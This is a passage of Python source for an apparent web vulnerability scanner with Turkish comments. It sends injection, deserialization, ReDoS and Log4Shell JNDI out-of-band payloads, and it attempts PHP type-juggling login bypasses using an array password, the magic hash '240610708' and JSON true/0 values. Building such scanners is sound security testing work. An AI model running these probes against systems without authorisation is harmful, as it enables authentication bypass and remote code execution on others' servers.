        method = str(form.get("method") or "GET").upper()
        inputs = [i for i in (form.get("inputs") or form.get("fields") or []) if isinstance(i, dict)]
        base_data = self.form_base_data(inputs)
        bases = self.submit_form_variants(action, dict(base_data), method,
                                          timeout=int(self.timeout), form=form)
        base_by_strat = {s: str(getattr(r, "text", "") or "")[:200_000] for s, r in bases}
        if not base_by_strat:
            return
        textual = [i for i in inputs if i.get("name")
                   and str(i.get("type") or "").lower() in _TEXTUAL_INPUT
                   and not _PASSWORD_NAME.search(str(i.get("name")))][: self.MAX_PARAMS_PER_TARGET]
        for inp in textual:
            name = str(inp["name"])
            for probe in self.probes:
                proven = False
                for pl in probe.payloads():
                    if not self._time_left():
                        return
                    self._count()
                    for strat, resp in self.submit_form_variants(
                            action, {**base_data, name: pl.value}, method,
                            timeout=int(self.timeout), form=form):
                        verdict = probe.judge(base_by_strat.get(strat, ""), resp, pl)
                        if verdict:
                            self._emit(verdict, action, name, pl.value, f"form-{strat}:{name}", resp)
                            proven = True
                            break
                    if proven:
                        break
            value = str(inp.get("value") or "")
            if classify_serialized(value):
                def _send(v: str, _n=name):
                    out = self.submit_form_variants(action, {**base_data, _n: v}, method,
                                                    timeout=int(self.timeout), form=form)
                    return out[0][1] if out else None
                self._deser_value(action, name, value, next(iter(base_by_strat.values())),
                                  _send, f"form:{name}")

    # ---- 3) deserialization ---------------------------------------------------
    def _deser_value(self, url: str, name: str, original: str, base_text: str,
                     send, location: str) -> None:
        """Serileştirilmiş değeri bilgi olarak kaydet; bozulmuş nesneyle hatayı yokla.

        Değer serileştirilmiş DEĞİLSE yalnız Java/PHP tohum nesneleri denenir
        (en yaygın sunucu deserializer'ları) — tabanda olmayan format-özgü hata şart.
        """
        if _SKIP_SERIAL_NAMES.search(name or ""):
            return
        fmt = classify_serialized(original)
        candidates: Iterable[SerialFormat]
        if fmt is not None:
            self.add("deserialization_surface", {
                "type": f"Serialized {fmt.name} object in client-controlled input",
                "severity": "Info", "url": url, "parameter": name, "injection_point": location,
                "evidence": f"değer {fmt.name} serileştirme imzası taşıyor: {original[:24]}…",
            })
            candidates = (fmt,)
        else:
            candidates = self.deser.formats[:2]
        for cand in candidates:
            if not self._time_left():
                return
            payload = self.deser.corrupt(cand, original if fmt is cand else "")
            resp = send(payload)
            verdict = self.deser.judge(cand, base_text, resp, payload)
            if verdict:
                self._emit(verdict, url, name, payload, location, resp)
                return

    def _cookie_unit(self, url: str) -> None:
        jar = getattr(self.session, "cookies", None)
        try:
            cookies = {c.name: c.value for c in jar} if jar is not None else {}
        except Exception as _swallowed:
            logger.debug("%s yutuldu: %r", "scanners.server_injection._cookie_unit", _swallowed)
            cookies = {}
        serial = {k: v for k, v in cookies.items()
                  if classify_serialized(v or "") and not _SKIP_SERIAL_NAMES.search(k)}
        if not serial:
            return
        base = self._get(url)
        base_text = str(getattr(base, "text", "") or "")[:200_000] if base is not None else ""
        for cname, cval in list(serial.items())[:4]:
            self._deser_value(url, cname, cval, base_text,
                              lambda v, _c=cname: self._get(url, cookies={_c: v}),
                              f"cookie:{cname}")

    # ---- 4) PHP type juggling -------------------------------------------------
    def _login_unit(self, form: Dict[str, Any]) -> None:
        action = str(form.get("action") or form.get("url") or "")
        method = str(form.get("method") or "POST").upper()
        if method != "POST" or not action.startswith(("http://", "https://")):
            return
        inputs = [i for i in (form.get("inputs") or form.get("fields") or []) if isinstance(i, dict)]
        secret = next((str(i["name"]) for i in inputs if i.get("name")
                       and (str(i.get("type") or "").lower() == "password"
                            or _PASSWORD_NAME.search(str(i["name"])))), None)
        if not secret:
            return
        data = self.form_base_data(inputs)

        def _wrong() -> Optional[Any]:
            return self._login_request(action, data={**data, secret: "ws" + secrets.token_hex(6)})

        b1, b2 = _wrong(), _wrong()
        if b1 is None or b2 is None:
            return
        s1, s2 = self.juggler.shape(b1), self.juggler.shape(b2)
        if s1.status in _BLOCKED or not self.juggler.consistent(s1, s2):
            return       # taban kararsız (CSRF tokenı, rastgele içerik) → karar verilemez
        json_base = {k: v for k, v in data.items() if k != secret}
        for kind, label in TypeJugglingProber.VARIANTS:
            if not self._time_left():
                return
            if kind == "array":
                body = {k: v for k, v in data.items() if k != secret}
                body[f"{secret}[]"] = ""
                resp = self._login_request(action, data=body)
                payload = f"{secret}[]="
            elif kind == "magic":
                resp = self._login_request(action, data={**data, secret: "240610708"})
                payload = f"{secret}=240610708"
            else:
                val: Any = True if kind == "true" else 0
                resp = self._login_request(action, json={**json_base, secret: val})
                payload = f'{{"{secret}": {"true" if val is True else "0"}}}'
            if resp is None:
                continue
            text = str(getattr(resp, "text", "") or "")
            warn = _STRCMP_WARN.search(text)
            hit = self.juggler.shape(resp)
            signals = self.juggler.bypass_signals(s1, hit)
            # Tek sinyal (ör. JSON'u reddeden form ucunda hata metni değişimi) zayıf:
            # en az iki bağımsız başarı sinyali + sonraki kontrol yine başarısız.
            if len(signals) >= 2:
                control = _wrong()          # durum değişmedi mi? (kilit/oran sınırı FP'si)
                if control is None or not self.juggler.consistent(s1, self.juggler.shape(control)):
                    continue
                self._emit(Verdict("Critical", "high",
                                   f"Gevşek karşılaştırma ({label}) ile kimlik doğrulama atlandı: "
                                   f"{'; '.join(signals)} — iki yanlış parola ve sonraki kontrol "
                                   f"girişi başarısız kaldı (auth bypass confirmed)",
                                   "PHP Type Juggling Authentication Bypass",
                                   {"technique": label}),
                           action, secret, payload, f"login:{secret}", resp)
                return
            if warn and not _STRCMP_WARN.search(str(getattr(b1, "text", "") or "")):
                self._emit(Verdict("Medium", "medium",
                                   f"Dizi girdisi karşılaştırma fonksiyonuna ulaştı: '{warn.group(0)}' "
                                   f"— strcmp/hash tip karışıklığı (atlama doğrulanmadı)",
                                   "PHP Type Juggling (Type Confusion)", {"technique": label}),
                           action, secret, payload, f"login:{secret}", resp)

    # ---- 5) ReDoS (sıralı — eşzamanlı yük zaman ölçümünü bozmasın) -----------
    def _timed(self, url: str) -> Optional[float]:
        t0 = time.monotonic()
        resp = self._get(url)
        if resp is None or _status(resp) == 0 or _status(resp) in _BLOCKED:
            return None
        return response_seconds(resp, time.monotonic() - t0)

    def _redos_unit(self, url: str, param: str) -> None:
        found = self.redos.probe(self._timed, lambda v: self.inject_param(url, param, v))
        if found:
            verdict, payload = found
            self._emit(verdict, url, param, payload, f"query:{param}")

    # ---- 6) Log4Shell (OAST jetonu; kanıt finalize OAST fazında) --------------
    def _oob_token(self, url: str, param: str, payload_tmpl: str, obfuscate: bool) -> str:
        from websecure.core.oast import new_oob_token, register_oob_token
        token = new_oob_token("ws")
        payload = log4j_payload(token, self.oast_domain or "", obfuscate=obfuscate)
        register_oob_token(token, {
            "type": "Log4Shell (CVE-2021-44228) — JNDI Lookup Injection",
            "url": url, "param": param, "payload": payload,
            "severity_strong": "Critical", "severity_dns": "High",
            "tags": ["log4shell", "cve-2021-44228", "rce", payload_tmpl],
        })
        self.oob_tokens_sent += 1
        return payload

    def _log4j_unit(self, url: str) -> None:
        """Bir uca iki istek: (1) her başlıkta ayrı jetonlu ``${jndi:…}``,
        (2) her query parametresinde ayrı jetonlu ``${lower:}`` gizlenmiş biçim.
        Yanıt hiçbir şey kanıtlamaz; jetonun DNS/LDAP etkileşimi gelirse finalize
        OAST fazı bulguyu bu kayıtla (uç + başlık/parametre) adlandırır."""
        headers = {h: self._oob_token(url, f"header:{h}", "header", False)
                   for h in LOG4J_HEADERS}
        self._get(url, headers=headers)
        params = parse_qsl(urlparse(url).query, keep_blank_values=True)[: self.MAX_PARAMS_PER_TARGET]
        if params and self._time_left():
            from urllib.parse import urlencode
            q = urlencode([(k, self._oob_token(url, k, "query", True)) for k, _v in params])
            self._get(url.split("?", 1)[0] + "?" + q)

    def _log4j_form(self, form: Dict[str, Any]) -> None:
        action = str(form.get("action") or form.get("url") or "")
        if not action.startswith(("http://", "https://")):
            return
        method = str(form.get("method") or "GET").upper()
        inputs = [i for i in (form.get("inputs") or form.get("fields") or []) if isinstance(i, dict)]
        data = self.form_base_data(inputs)
        for i in inputs:
            name = str(i.get("name") or "")
            if name and str(i.get("type") or "").lower() in _TEXTUAL_INPUT | {"password"}:
                data[name] = self._oob_token(action, name, "form", False)
        self._count()
        self.submit_form_variants(action, data, method, timeout=int(self.timeout), form=form)

    # ---- 7) ORM filtre sızıntısı / 8) CSV dışa aktarım ------------------------
    def _orm_unit(self, url: str) -> None:
        base = self._get(url)
        count = json_item_count(base)
        if not count:
            return
        found = self.orm.probe(self._get, url, count, json_item_keys(base))
        if found:
            verdict, payload = found
            self._emit(verdict, url, payload, payload, f"query:{payload}")

    def _csv_unit(self, url: str) -> None:
        resp = self._get(url)
        if resp is None or _status(resp) != 200:
            return
        headers = getattr(resp, "headers", {}) or {}
        ctype = str(headers.get("Content-Type", "")).lower()
        disp = str(headers.get("Content-Disposition", "")).lower()
        if not ("csv" in ctype or ".csv" in disp or urlparse(url).path.lower().endswith(".csv")):
            return
        cells = formula_cells(str(getattr(resp, "text", "") or ""))
        if cells:
            self._emit(Verdict(
                "Low", "medium",
                f"CSV dışa aktarımında {len(cells)} hücre formül karakteriyle başlıyor ve "
                f"nötrleştirilmemiş (ör. {cells[0]!r}). Kullanıcı girdisi bu dosyaya giriyorsa "
                "tabloda açan kişinin bilgisayarında formül/komut çalıştırılabilir; girdinin "
                "kimden geldiğini elle doğrulayın",
                "CSV/Formula Injection (Unneutralized Export)",
                {"needs_manual_verification": True, "cells": cells}), url, "", cells[0],
                "export", resp)

    # ---- orkestrasyon ---------------------------------------------------------
    def _extra_units(self, target: str, endpoints: List[str], collections: List[str],
                     forms: List[Dict[str, Any]]) -> List[Tuple[str, Any]]:
        units: List[Tuple[str, Any]] = []
        pool = list(dict.fromkeys([u for u in [target, *endpoints, *collections] if u]))
        if self.oast_domain:
            seen_paths: set = set()
            for u in pool:
                path = u.split("?", 1)[0]
                if path in seen_paths:
                    continue
                seen_paths.add(path)
                units.append(("log4j", u))
                if len(seen_paths) >= self.MAX_LOG4J_URLS:
                    break
            for f in forms[: self.MAX_FORMS]:
                units.append(("log4j_form", f))
        apis = sorted(pool, key=lambda u: 0 if self._API_PATH.search(u) else 1)
        units += [("orm", u) for u in apis[: self.MAX_ORM_URLS]]
        units += [("csv", u) for u in [u for u in pool if _EXPORT_URL.search(u)][: self.MAX_CSV_URLS]]
        return units

    def run(self, target: str, **kwargs) -> List[Dict[str, Any]]:
        endpoints: List[str] = list(kwargs.get("endpoints") or [])
        collections: List[str] = [u for u in (kwargs.get("collections") or []) if isinstance(u, str)]
        forms: List[Dict[str, Any]] = [f for f in (kwargs.get("forms") or []) if isinstance(f, dict)]
        if target and target not in endpoints:
            endpoints.insert(0, target)

        units: List[Tuple[str, Any]] = []
        seen = set()
        for u in endpoints[: self.MAX_TARGETS]:
            for p, _v in parse_qsl(urlparse(u).query, keep_blank_values=True)[: self.MAX_PARAMS_PER_TARGET]:
                key = (u.split("?", 1)[0], p)
                if key in seen:
                    continue
                seen.add(key)
                units.append(("query", (u, p)))
        for f in forms[: self.MAX_FORMS]:
            units.append(("form", f))
        logins = [f for f in forms if any(
            isinstance(i, dict) and str(i.get("type") or "").lower() == "password"
            for i in (f.get("inputs") or f.get("fields") or []))]
        for f in logins[: self.MAX_LOGIN_FORMS]:
            units.append(("login", f))
        redos_units = [a for k, a in units if k == "query"][: self.MAX_REDOS_UNITS]
        units += self._extra_units(target, endpoints, collections, forms)

        handlers = {
            "query": lambda a: self._query_unit(*a),
            "form": self._form_unit,
            "login": self._login_unit,
            "log4j": self._log4j_unit,
            "log4j_form": self._log4j_form,
            "orm": self._orm_unit,
            "csv": self._csv_unit,
        }

        def _do(kind: str, arg: Any) -> None:
            if self._time_left():
                handlers[kind](arg)

        # ContextThreadPoolExecutor: işçi ACTIVE_PHASE'i devralır (aksi halde POST engellenir).
        with ContextThreadPoolExecutor(max_workers=max(1, min(self._max_workers, 6))) as exe:
            futs = [exe.submit(_do, k, a) for k, a in units]
            for fut in as_completed(futs):
                try:
                    fut.result()
                except Exception as exc:  # noqa: BLE001 — birim hatası taramayı düşürmesin
                    self.logger.debug(f"[{self.name}] birim hatası: {exc!r}")
        for url, param in redos_units:
            if not self._time_left():
                break
            try:
                self._redos_unit(url, param)
            except Exception as exc:  # noqa: BLE001 — birim hatası taramayı düşürmesin
                self.logger.debug(f"[{self.name}] ReDoS birimi: {exc!r}")
        if target and self._time_left():
            self._cookie_unit(target)
        self.add("meta", {"stage": self.name, "units": len(units),
                          "requests": self.requests_sent, "findings": len(self.findings),
                          "oob_tokens": self.oob_tokens_sent,
                          "log4j": "sent" if self.oast_domain else "skipped:no-oast"})
        return self.findings


def run(url: str, session=None, results: Optional[Dict] = None, debug: bool = False,
        endpoints: Optional[List[str]] = None, forms: Optional[List[Dict]] = None,
        timeout: float = 10.0, budget_seconds: Optional[float] = None,
        collections: Optional[List[str]] = None, oast_domain: Optional[str] = None,
        **_) -> List[Dict]:
    """Modül giriş noktası (faz runner'ı + benchmark ``run(url, session=…)`` uyumlu)."""
    deadline = time.monotonic() + float(budget_seconds) if budget_seconds else None
    scanner = ServerInjectionScanner(session=session, results=results, debug=debug,
                                     timeout=timeout, deadline=deadline,
                                     oast_domain=oast_domain)
    return scanner.run(url, endpoints=endpoints or [], forms=forms or [],
                       collections=collections or [])
